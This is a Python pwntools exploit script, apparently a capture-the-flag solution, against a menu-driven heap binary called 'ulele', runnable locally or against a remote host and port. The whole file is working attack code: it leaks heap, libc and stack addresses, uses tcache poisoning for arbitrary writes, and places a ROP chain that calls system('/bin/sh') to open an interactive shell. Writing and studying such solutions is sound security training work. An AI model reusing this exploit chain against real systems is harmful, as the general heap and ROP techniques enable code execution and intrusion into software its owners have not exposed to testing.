from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./ulele"
exe = ELF(_path)
libc = ELF("./libc.so.6")

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return process(_path)

def p(_data):
    return p64(_data, endian = 'little')

def _log(_str, _data):
    print(f"{_str}: {hex(_data)}")

chall = conn()

def check():
    chall.interactive()
    exit()

NEW = b'1\n'
VIEW = b'2\n'
DEL = b'3\n'
EXT = b'4\n'

def _op(_key, data):
    chall.sendafter(_key, data)

def _new(payload):
    _op(b'>> ', NEW)
    _op(b':', payload)

def _del(idx):
    _op(b'>> ', DEL)
    _op(b':', str(idx).encode() + b'\n')

def _view(idx):
    _op(b'>> ', VIEW)
    _op(b':', str(idx).encode() + b'\n')

def _leak(idx):
    _view(idx)
    chall.recvuntil(b'Data: ')
    return int.from_bytes(chall.recvuntil(b'\n')[:-1], 'little')

def _overwrite(_addr, _val, _heap_base):
    for i in range(4):
        _del(0x117)
        _new(p(0x71) * 12 + b'\n')
        _del(0x104)
    _new(p(_addr ^ _heap_base) * 2 + b'\n')
    _new(p(_addr ^ _heap_base) * 2 + b'\n')
    _new(_val)

def main():
    for i in range(0x20):
        _new(p(0x71) * 12 + b'\n')
    _del(0x104)
    _del(0x105)
    _heap_base = _leak(0x4)
    _arr = (_leak(0x5) ^ _heap_base) - 0x8b0
    _log("Heap base", _heap_base)
    _log("Arr", _arr)

    _new(p(0x71) * 12 + b'\n')
    _new(p(0x71) * 12 + b'\n')
    _overwrite(_arr + 0x650, p(_arr + 0x670) + p(0x441) * 11 + b'\n', _heap_base)
    _del(0x100)
    libc.address = _leak(0) - 0x1f6ce0
    _log("Libc", libc.address)

    _overwrite(_arr + 0x650, p(libc.sym['environ']) + p(0x441) * 11 + b'\n', _heap_base)
    _stack = _leak(0)
    _log("Stack", _stack)

    context.clear(arch='amd64')
    _rop = ROP(libc)
    _rop.raw(_stack)
    _rop.raw(_rop.ret.address)
    _rop.system(next(libc.search(b"/bin/sh\0")))
    _overwrite(_stack - 0x188, _rop.chain(),  _heap_base)
    check()

if __name__ == "__main__":
    main()
